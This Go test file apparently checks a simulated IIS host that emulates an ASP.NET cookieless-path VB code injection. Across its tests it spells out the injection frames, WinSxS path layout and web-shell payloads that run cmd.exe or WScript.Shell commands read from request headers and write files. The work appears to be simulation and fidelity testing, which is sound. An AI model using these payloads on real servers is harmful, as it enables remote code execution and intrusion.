package winshell

import (
	"slices"
	"strings"
	"testing"
)

const (
	winsxs       = "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2"
	webadminPath = "/.../.../.../.../.../.../.../.../Windows/WinSxS/" + winsxs + "/default.aspx"
)

func inject(t testing.TB, code string) InjectResponse {
	return Inject(InjectRequest{Host: testHost(t), Path: "/(S(ab12cd34ef56gh78))/x\u201c\u2028" + code + "\u2028'" + webadminPath, Tools: tools})
}

func TestInject(t *testing.T) {
	r := inject(t, `Response.AddHeader("X-Marker", "nemesiis")`)
	if !r.Injected || len(r.Headers) != 1 || r.Headers[0] != [2]string{"X-Marker", "nemesiis"} {
		t.Fatalf("marker: %+v", r)
	}
	if r.Events[0].Parent == "" || !strings.HasSuffix(r.Events[0].Image, "vbc.exe") {
		t.Errorf("no compiler event: %+v", r.Events)
	}
	r = inject(t, `Response.Write("q7Zr" & Chr(45) & "91")`)
	if r.Body != "q7Zr-91" {
		t.Errorf("echo: %q %v", r.Body, r.Unparsed)
	}
	r = inject(t, `Dim o = Process.Start(New ProcessStartInfo("cmd.exe", "/c whoami") With {.RedirectStandardOutput = True, .UseShellExecute = False}).StandardOutput.ReadToEnd()`+"\u2028Response.Write(o)")
	if r.Body != "iis apppool\\bwpay\r\n" || len(r.Unparsed) > 0 {
		t.Errorf("object initialiser: %q %v", r.Body, r.Unparsed)
	}
	// UseShellExecute is True unless set: .NET refuses the redirection and starts nothing.
	r = inject(t, `Dim o = Process.Start(New ProcessStartInfo("cmd.exe", "/c whoami") With {.RedirectStandardOutput = True}).StandardOutput.ReadToEnd()`+"\u2028Response.Write(o)")
	if r.Error != "The Process object must have the UseShellExecute property set to false in order to redirect IO streams." || r.Body != "" || len(r.Events) != 1 {
		t.Errorf("shell redirect: %+v", r)
	}
	r = inject(t, `Response.Write("NEMESIIS-RCE:" & CreateObject("WScript.Shell").Exec("cmd /c whoami & hostname").StdOut.ReadAll() & "NEMESIIS-END")`)
	if !strings.Contains(r.Body, "NEMESIIS-RCE:iis apppool\\bwpay\r\nBWP-WEB01") || r.Class != "discover" {
		t.Errorf("exec: %q %v", r.Body, r.Unparsed)
	}
	r = inject(t, `System.IO.File.WriteAllText("C:\Windows\Temp\o", CreateObject("WScript.Shell").Exec("cmd /c whoami").StdOut.ReadAll())`)
	if c, ok := r.Changes[`C:\Windows\Temp\o`]; !ok || !strings.Contains(c.Data, "bwpay") {
		t.Errorf("write: %+v %v", r.Changes, r.Unparsed)
	}
	// Process.Start(file, args) goes through the shell, so its output was not redirected: the command
	// runs, reading its output raises, and nothing is written.
	r = inject(t, `System.IO.File.WriteAllText("C:\Windows\Temp\o", System.Diagnostics.Process.Start("cmd.exe", "/c whoami").StandardOutput.ReadToEnd())`)
	if _, ok := r.Changes[`C:\Windows\Temp\o`]; ok || r.Error != "StandardOut has not been redirected or the process hasn't started yet." || len(r.Events) < 2 {
		t.Errorf("unredirected read: %+v", r)
	}
	r = inject(t, `IO.File.WriteAllText("C:\inetpub\bwpay\x.aspx", "<%@ Page %>")`)
	for p := range r.Changes {
		if strings.HasPrefix(p, `C:\inetpub`) {
			t.Errorf("wrote into the web root: %+v", r.Changes)
		}
	}
	if r.Error != `Access to the path 'C:\inetpub\bwpay\x.aspx' is denied.` {
		t.Errorf("refused write raised nothing: %+v", r)
	}
	// Signs without a breakout are a probe, not an injection.
	if r := Inject(InjectRequest{Host: testHost(t), Path: "/(S(ab12cd34ef56gh78))" + webadminPath}); r.Injected || len(r.Signs) < 2 {
		t.Errorf("probe: %+v", r)
	}
	// Header names that could split the response are refused.
	if r := inject(t, `Response.AddHeader("Set-Cookie: x", "y")`); len(r.Headers) != 0 {
		t.Errorf("bad header kept: %+v", r.Headers)
	}
}

// frame wraps statements in the frame every public NemesIIS tool sends, as the collection plan's
// 2-nemesiis-templates.py writes it, and places it in its universal layout.
func frame(token, tail string, body ...string) string {
	lines := append(append([]string{":\u201d,1)", "#If P=0", "End Sub", "Shared Sub New"}, body...), "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf", "'"+tail)
	return token + "/" + strings.Join(lines, "\u2028") + strings.Repeat("/...", 8) + "/Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2/default.aspx/" + strings.Repeat("s", 42) + "/.."
}

func TestInjectFrame(t *testing.T) {
	h := testHost(t)
	check := []string{"Dim r=HttpContext.Current.Response", "r.Write(\u201cNEMESIIS-R\u201d)", "r.Write(\u201cCE:\u201d)", "r.Write(System.Environment.MachineName)",
		"r.Headers(\u201cX-NemesIIS\u201d)=\u201c1abe1abe\u201d", "r.Flush", "r.End", "r.Write(\u201cafter End\u201d)"}
	r := Inject(InjectRequest{Host: h, Path: frame("/(X(A))", "", check...), Tools: tools})
	if r.Error != "" || r.Body != "NEMESIIS-RCE:BWP-WEB01" || len(r.Headers) != 1 || r.Headers[0] != [2]string{"X-NemesIIS", "1abe1abe"} || len(r.Unparsed) > 0 {
		t.Fatalf("check: %+v", r)
	}
	if !strings.HasSuffix(r.Events[0].Image, "vbc.exe") {
		t.Errorf("no compiler event: %+v", r.Events)
	}
	// The page type is built once per path, whatever the cookieless token: its initialiser does not run again.
	for _, tok := range []string{"/(X(A))", "/(S(ab12cd34ef56gh78))", ""} {
		if r := Inject(InjectRequest{Host: h, Path: frame(tok, "", check...), Tools: tools}); !r.Injected || !r.Cached || r.Body != "" || len(r.Events) > 0 {
			t.Errorf("repeat with token %q ran again: %+v", tok, r)
		}
	}
	if r := Inject(InjectRequest{Host: h, Path: frame("/(X(A))", "9f3c", check...), Tools: tools}); r.Cached || r.Body == "" {
		t.Errorf("a new path did not build: %+v", r)
	}

	// Two requests, as the tools run a command: the first starts cmd with its output sent to files, the second reads them back.
	hdr := map[string]string{"x-c": `/c (whoami) > "%TEMP%\o" 2> "%TEMP%\e" & echo LB-END >> "%TEMP%\o"`}
	r = Inject(InjectRequest{Host: h, Headers: hdr, Tools: tools, Path: frame("/(X(A))", "a1",
		"Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo(\u201ccmd\u201d,HttpContext.Current.Request.Headers(\u201cX-C\u201d))With{.UseShellExecute=False}).WaitForExit()")})
	if r.Error != "" || len(r.Unparsed) > 0 || len(r.Uncovered) > 0 || len(r.Events) < 2 || !strings.Contains(r.Events[1].Cmdline, "(whoami)") {
		t.Fatalf("spawn: %+v", r)
	}
	r = Inject(InjectRequest{Host: h, Tools: tools, Path: frame("/(X(A))", "a2",
		"Dim r=HttpContext.Current.Response", "Dim t=System.IO.Path.GetTempPath", "r.WriteFile(t & \u201co\u201d)", "r.WriteFile(t & \u201ce\u201d)", "r.End")})
	if r.Error != "" || !strings.HasPrefix(r.Body, "iis apppool\\bwpay\r\nLB-END") {
		t.Fatalf("read: %q %+v", r.Body, r)
	}

	// A file that is not there raises FileNotFoundException: a Catch takes it, else the page fails.
	r = Inject(InjectRequest{Host: h, Tools: tools, Headers: map[string]string{"x-o": `C:\Windows\Temp\nope\`}, Path: frame("/(X(A))", "a3",
		"Dim r=HttpContext.Current.Response,d=HttpContext.Current.Request.Headers(\u201cX-O\u201d)", "Try", "r.WriteFile(d & \u201co\u201d)",
		"Catch e As Exception", "r.Write(\u201c[ERR]\u201d&e.Message)", "End Try", "r.End")})
	if r.Error != "" || r.Body != `[ERR]Could not find a part of the path 'C:\Windows\Temp\nope\o'.` {
		t.Errorf("caught: %q %+v", r.Body, r)
	}
	r = Inject(InjectRequest{Host: h, Tools: tools, Path: frame("/(X(A))", "a4", "Dim r=HttpContext.Current.Response", "r.Write(\u201cx\u201d)", "r.WriteFile(\u201cC:\u201d)")})
	if !r.Injected || r.Error == "" {
		t.Errorf("uncaught: %+v", r)
	}

	// A ProcessStartInfo built property by property, its output read and sent back in Base64.
	r = Inject(InjectRequest{Host: testHost(t), Tools: tools, Path: frame("/(X(A))", "",
		"Try", "Dim psi As New System.Diagnostics.ProcessStartInfo", "psi.FileName = \u201ccmd.exe\u201d", "psi.Arguments = \u201c/c whoami\u201d",
		"psi.RedirectStandardOutput = True", "psi.RedirectStandardError = True", "psi.UseShellExecute = False", "Dim p = System.Diagnostics.Process.Start(psi)",
		"Dim out = p.StandardOutput.ReadToEnd() & p.StandardError.ReadToEnd()", "p.WaitForExit(5000)",
		"Dim b64 = Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes(out))", "Dim r = HttpContext.Current.Response",
		"r.Headers(\u201cX-Out\u201d) = b64", "r.End", "Catch ex As Exception", "HttpContext.Current.Response.Write(\u201cERR:\u201d&ex.Message)", "End Try")})
	if len(r.Headers) != 1 || r.Headers[0][1] != "aWlzIGFwcHBvb2xcYndwYXkNCg==" || len(r.Unparsed) > 0 {
		t.Errorf("psi: %+v", r)
	}
	// WScript.Shell's Exec held in a variable, two statements on one line.
	r = Inject(InjectRequest{Host: testHost(t), Tools: tools, Headers: map[string]string{"x-cmd": "hostname"}, Path: frame("/(X(A))", "",
		"Dim r=HttpContext.Current.Response", "Dim o=CreateObject(\u201cWScript.Shell\u201d).Exec(HttpContext.Current.Request.Headers(\u201cX-Cmd\u201d))",
		"r.Write(o.StdOut.ReadAll()):r.End")})
	if r.Body != "BWP-WEB01\r\n" {
		t.Errorf("exec object: %q %v", r.Body, r.Unparsed)
	}
}

// The request reaches a page only where the world has one: the persona's build carries the 4.7.2
// WinSxS copies, a name from another build or a page that is not there gets 404 (nothing injected),
// and a C# page fails to build.
func TestInjectTarget(t *testing.T) {
	h := testHost(t)
	if out := Run(h, `dir /b C:\Windows\WinSxS\*aspnet_webadmin*`, tools).Stdout; !strings.Contains(out, winsxs+"\r\n") ||
		!strings.Contains(out, "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8\r\n") {
		t.Errorf("WinSxS listing: %q", out)
	}
	check := []string{"Dim r=HttpContext.Current.Response", "r.Write(\u201cNEMESIIS-RCE\u201d)", "r.End"}
	ok := frame("/(X(A))", "", check...)
	for _, other := range []string{"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
		"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.99999.0_none_deadbeefdeadbeef", "totally_not_a_dir", winsxs + "/nothere.aspx/x"} {
		r := Inject(InjectRequest{Host: h, Root: `C:\inetpub\bwpay`, Path: strings.Replace(ok, winsxs+"/default.aspx", other, 1), Tools: tools})
		if r.Injected || r.Body != "" || len(r.Events) > 0 {
			t.Errorf("%s ran: %+v", other, r)
		}
	}
	// AabyssZG's page-cookieless layout: one "..." back to the web root, then an app page.
	h.Files[`C:\inetpub\bwpay\cs.aspx`] = `<%@ Page Language="C#" AutoEventWireup="true" %>`
	h.dirty()
	page := func(name string) string {
		return strings.Replace(frame("/(X(A))", "", check...), strings.Repeat("/...", 8)+"/Windows/WinSxS/"+winsxs+"/default.aspx", "/.../"+name, 1)
	}
	if r := Inject(InjectRequest{Host: h, Root: `C:\inetpub\bwpay`, Path: page("cs.aspx"), Tools: tools}); !r.Injected || r.Error != "compilation error" || r.Body != "" || len(r.Events) > 0 {
		t.Errorf("C# page: %+v", r)
	}
	if r := Inject(InjectRequest{Host: h, Root: `C:\inetpub\bwpay`, Path: page("Default.aspx"), Tools: tools}); r.Error != "" || r.Body != "NEMESIIS-RCE" {
		t.Errorf("page with no Language: %+v", r)
	}
	if r := Inject(InjectRequest{Host: h, Root: `C:\inetpub\bwpay`, Path: page("vb.aspx"), Tools: tools}); r.Injected {
		t.Errorf("missing page: %+v", r)
	}
}

// Exceptions as .NET Framework raises them: unredirected streams, refused writes, and the first
// Catch whose class matches.
func TestInjectExceptions(t *testing.T) {
	run := func(hdr map[string]string, body ...string) InjectResponse {
		return Inject(InjectRequest{Host: testHost(t), Headers: hdr, Path: frame("/(X(A))", "", body...), Tools: tools})
	}
	q := func(v string) string { return "\u201c" + v + "\u201d" }
	// iisniper's vb_cmd_body: Process.Start(file, args) leaves UseShellExecute True.
	r := run(nil, "Try", "Dim p=System.Diagnostics.Process.Start("+q("cmd.exe")+","+q("/c whoami")+")", "p.WaitForExit(5000)",
		"Dim o=p.StandardOutput.ReadToEnd()", "Dim r=HttpContext.Current.Response", "r.Write("+q("OUT:")+"&o)", "r.End",
		"Catch e As Exception", "HttpContext.Current.Response.Write("+q("ERR:")+"&e.Message)", "End Try")
	if r.Error != "" || r.Body != "ERR:StandardOut has not been redirected or the process hasn't started yet." || len(r.Events) < 2 {
		t.Errorf("shell-started process: %+v", r)
	}
	r = run(nil, "Dim p=Process.Start(New ProcessStartInfo("+q("cmd")+","+q("/c whoami")+") With {.UseShellExecute=False,.RedirectStandardOutput=True})",
		"Response.Write(p.StandardOutput.ReadToEnd() & p.StandardError.ReadToEnd())")
	if r.Error != "StandardError has not been redirected." || r.Body != "" {
		t.Errorf("stderr not redirected: %+v", r)
	}
	// cleverg0d's write test: "W" only if the write went through.
	wtest := []string{"Dim d=HttpContext.Current.Request.Headers(" + q("X-O") + ")", "System.IO.File.WriteAllText(d & " + q("p") + ", " + q("x") + ")",
		"HttpContext.Current.Response.Write(" + q("W") + ")"}
	for dir, want := range map[string]string{`C:\Windows\System32\`: `Access to the path 'C:\Windows\System32\p' is denied.`,
		`C:\nope\nope\`: `Could not find a part of the path 'C:\nope\nope\p'.`, `C:\Windows\Temp\`: ""} {
		r := run(map[string]string{"x-o": dir}, wtest...)
		if _, wrote := r.Changes[dir+"p"]; r.Error != want || (want == "") != (r.Body == "W") || wrote != (want == "") {
			t.Errorf("write to %s: %+v", dir, r)
		}
	}
	// FileNotFoundException is an IOException, not a DirectoryNotFoundException.
	catch := func(clauses ...string) InjectResponse {
		return run(nil, append(append([]string{"Dim r=HttpContext.Current.Response", "Try", "r.WriteFile(" + q("C:\\nope.txt") + ")"}, clauses...), "End Try")...)
	}
	if r := catch("Catch e As System.IO.DirectoryNotFoundException", "r.Write("+q("[DNF]")+")", "Catch e As IOException", "r.Write("+q("[IO]")+")",
		"Catch e As Exception", "r.Write("+q("[GEN]")+")"); r.Error != "" || r.Body != "[IO]" {
		t.Errorf("first matching Catch: %+v", r)
	}
	if r := catch("Catch e As DirectoryNotFoundException", "r.Write("+q("[DNF]")+")", "Finally", "r.Write("+q("[FIN]")+")"); r.Error != `Could not find file 'C:\nope.txt'.` || r.Body != "[FIN]" {
		t.Errorf("no matching Catch: %+v", r)
	}
}

// The Process object forms public ASP.NET web shells use, the command line read from the request.
func TestInjectProcess(t *testing.T) {
	q := func(v string) string { return "\u201c" + v + "\u201d" }
	run := func(query map[string]string, body ...string) InjectResponse {
		return Inject(InjectRequest{Host: testHost(t), Query: query, Path: frame("/(X(A))", "", body...), Tools: tools})
	}
	c := map[string]string{"c": "/c whoami", "d": `C:\Windows\Temp`}
	props := []string{"p.StartInfo.FileName = " + q("cmd.exe"), "p.StartInfo.Arguments = Request.QueryString(" + q("c") + ")",
		"p.StartInfo.UseShellExecute = False", "p.StartInfo.RedirectStandardOutput = True", "p.StartInfo.RedirectStandardError = True",
		"p.StartInfo.CreateNoWindow = True"}
	tail := []string{"p.Start()", "Response.Write(p.StandardOutput.ReadToEnd() & p.StandardError.ReadToEnd())", "p.WaitForExit()", "p.Close()"}
	for _, decl := range []string{"Dim p As New Process()", "Dim p = New System.Diagnostics.Process", "Dim p As Diagnostics.Process = New Diagnostics.Process()"} {
		r := run(c, append(append([]string{decl}, props...), tail...)...)
		if r.Error != "" || r.Body != "iis apppool\\bwpay\r\n" || len(r.Unparsed) > 0 || r.Class != "discover" || len(r.Events) < 2 || r.Events[1].Cmdline != "cmd.exe /c whoami" {
			t.Errorf("%s: %+v", decl, r)
		}
	}
	// StartInfo given whole, and Process.Start(psi) with the arguments in the constructor.
	r := run(c, "Dim psi As New ProcessStartInfo("+q("cmd.exe")+", Request("+q("c")+"))", "psi.UseShellExecute = False", "psi.RedirectStandardOutput = True",
		"Dim p As New Process With {.StartInfo = psi}", "p.Start", "Response.Write(p.StandardOutput.ReadToEnd)",
		"Dim o = Process.Start(psi).StandardOutput.ReadToEnd()", "Response.Write(o)")
	if r.Error != "" || r.Body != strings.Repeat("iis apppool\\bwpay\r\n", 2) || len(r.Unparsed) > 0 {
		t.Errorf("StartInfo = psi: %+v", r)
	}
	// WorkingDirectory: the command runs there; a folder that is not there starts nothing.
	r = run(map[string]string{"c": "/c cd", "d": `C:\Windows\Temp`}, append([]string{"Dim p As New Process()", "p.StartInfo.WorkingDirectory = Request.QueryString(" + q("d") + ")"},
		append(props, tail...)...)...)
	if r.Error != "" || r.Body != "C:\\Windows\\Temp\r\n" {
		t.Errorf("working directory: %+v", r)
	}
	r = run(map[string]string{"c": "/c cd", "d": `C:\nope`}, append([]string{"Dim p As New Process()", "p.StartInfo.WorkingDirectory = Request.QueryString(" + q("d") + ")"},
		append(props, tail...)...)...)
	if r.Error != "The directory name is invalid" || r.Body != "" || len(r.Events) != 1 {
		t.Errorf("missing working directory: %+v", r)
	}
	// .NET's refusals: no file name, redirection with UseShellExecute left True, streams and waits before Start.
	for _, x := range [][]string{
		{"Cannot start process because a file name has not been provided.", "Dim p As New Process()", "p.Start()"},
		{"The Process object must have the UseShellExecute property set to false in order to redirect IO streams.", "Dim p As New Process()",
			"p.StartInfo.FileName = " + q("cmd.exe"), "p.StartInfo.RedirectStandardOutput = True", "p.Start()"},
		{"StandardOut has not been redirected or the process hasn't started yet.", "Dim p As New Process()", "Response.Write(p.StandardOutput.ReadToEnd())"},
		{"No process is associated with this object.", "Dim p As New Process()", "p.WaitForExit()"},
	} {
		if r := run(c, x[1:]...); r.Error != x[0] || len(r.Events) != 1 {
			t.Errorf("%s: %+v", x[0], r)
		}
	}
}

// Request values as ASP.NET reads them: QueryString, Form, Cookies (and .Value), ServerVariables,
// and Request("x"), which looks in the query string, the form, the cookies and the server variables in turn.
func TestInjectRequestValues(t *testing.T) {
	q := func(v string) string { return "\u201c" + v + "\u201d" }
	req := InjectRequest{Tools: tools, Query: map[string]string{"a": "q1", "b": "q2"}, Form: map[string]string{"b": "f2", "c": "f3"},
		Cookies: map[string]string{"c": "k3", "d": "k4"}, Headers: map[string]string{"x-e": "h5"}}
	w := func(e string) string { return "Response.Write(" + e + " & " + q("|") + ")" }
	req.Host, req.Path = testHost(t), frame("/(X(A))", "", w("Request.QueryString("+q("A")+")"), w("Request.Form("+q("c")+")"),
		w("Request.Cookies("+q("d")+").Value"), w("HttpContext.Current.Request.ServerVariables("+q("HTTP_X_E")+")"),
		w("Request("+q("b")+")"), w("Request.Params("+q("c")+")"), w("Request.Item("+q("d")+")"), w("Request("+q("http_x_e")+")"),
		w("Request.QueryString.Get("+q("nope")+")"))
	if r := Inject(req); r.Error != "" || r.Body != "q1|f3|k4|h5|q2|f3|k4|h5||" || len(r.Unparsed) > 0 {
		t.Errorf("request values: %+v", r)
	}
	// the other server variables come from the request's table; a name it lacks is unparsed
	req.Vars = map[string]string{"APPL_PHYSICAL_PATH": `C:\inetpub\wwwroot\`, "SERVER_SOFTWARE": "Microsoft-IIS/10.0"}
	req.Path = frame("/(X(A))", "", w("Request.ServerVariables("+q("appl_physical_path")+")"), w("Request("+q("SERVER_SOFTWARE")+")"))
	if r := Inject(req); r.Error != "" || r.Body != `C:\inetpub\wwwroot\|Microsoft-IIS/10.0|` || len(r.Unparsed) > 0 {
		t.Errorf("server variables: %+v", r)
	}
	req.Path = frame("/(X(A))", "", w("Request.ServerVariables("+q("ALL_RAW")+")"))
	if r := Inject(req); len(r.Unparsed) == 0 {
		t.Errorf("a server variable the table lacks: %+v", r)
	}
}

// A frame that would not compile runs nothing: no command, no header, no output, no assembly.
func TestInjectFrameRejected(t *testing.T) {
	cmd := "Process.Start(\u201ccmd.exe\u201d,\u201c/c whoami\u201d)"
	hdr := "Response.AddHeader(\u201cX-A\u201d,\u201cb\u201d)"
	ok := []string{":\u201d,1)", "#If P=0", "End Sub", "Shared Sub New", cmd, hdr, "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf"}
	bad := map[string][]string{
		"no #EndIf":            ok[:9],
		"no pragma close":      append([]string{":\u201d"}, ok[1:]...),
		"no End Sub before":    slices.Delete(slices.Clone(ok), 2, 3),
		"Const of another sym": slices.Replace(slices.Clone(ok), 8, 9, "#Const Q=1"),
		"Const back to zero":   slices.Replace(slices.Clone(ok), 8, 9, "#Const P=0"),
		"Sub without __ctrl":   slices.Replace(slices.Clone(ok), 7, 8, "Sub R()"),
		"modifier on New":      slices.Replace(slices.Clone(ok), 3, 4, "Public Shared Sub New"),
		"code after #EndIf":    append(slices.Clone(ok), hdr),
		"Try without End Try":  slices.Insert(slices.Clone(ok), 4, "Try"),
		"Catch outside Try":    slices.Insert(slices.Clone(ok), 6, "Catch e As Exception"),
	}
	path := func(lines []string) string {
		return "/(X(A))/" + strings.Join(lines, "\u2028") + "\u2028'" + webadminPath
	}
	if r := Inject(InjectRequest{Host: testHost(t), Path: path(ok), Tools: tools}); r.Error != "" || len(r.Headers) != 1 {
		t.Fatalf("well-formed frame: %+v", r)
	}
	for name, lines := range bad {
		r := Inject(InjectRequest{Host: testHost(t), Path: path(lines), Tools: tools})
		if !r.Injected || r.Error == "" || len(r.Headers) > 0 || r.Body != "" || len(r.Events) > 0 || len(r.Changes) > 0 {
			t.Errorf("%s: %+v", name, r)
		}
	}
}

func FuzzInjectFrame(f *testing.F) {
	for _, s := range []string{"Dim r=HttpContext.Current.Response\u2028r.Write(\u201ca\u201d)\u2028r.End",
		"Try\u2028Response.WriteFile(\u201cC:\\x\u201d)\u2028Catch e As Exception\u2028Response.Write(e.Message)\u2028End Try",
		"Dim psi As New ProcessStartInfo With {.FileName=\u201ccmd\u201d,.Arguments=\u201c/c dir\u201d}\u2028Dim p=Process.Start(psi)\u2028Response.Headers(\u201cX\u201d)=Convert.ToBase64String(p.StandardOutput.ReadToEnd())",
		"Dim o=CreateObject(\u201cWScript.Shell\u201d).Exec(Request.Headers(\u201cX\u201d)):Response.Write(o.StdOut.ReadAll())",
		"Try\u2028File.WriteAllText(\u201cC:\\x\\y\u201d,\u201cz\u201d)\u2028Catch e As IO.IOException\u2028Response.Write(1)\u2028Catch e As Exception\u2028Response.Write(e.Message)\u2028Finally\u2028Response.End\u2028End Try",
		"Dim p=Process.Start(New ProcessStartInfo(\u201ccmd\u201d,Request.Headers(\u201cX\u201d)) With {.UseShellExecute=False,.RedirectStandardOutput=True})\u2028Response.Write(p.StandardError.ReadToEnd())"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, body string) {
		Inject(InjectRequest{Host: testHost(t), Path: frame("/(X(A))", "", body), Headers: map[string]string{"x": "whoami"}, Tools: tools})
	})
}

func FuzzInject(f *testing.F) {
	for _, s := range []string{`Response.Write("a" & Chr(65))`, `CreateObject("WScript.Shell").Exec("cmd /c dir").StdOut.ReadAll()`,
		`Dim x = "y" : Response.Write(x)`, `Process.Start("cmd.exe","/c echo hi > C:\Windows\Temp\e")`, `Response.AddHeader("X-A","b")`} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, code string) {
		inject(t, code)
	})
}
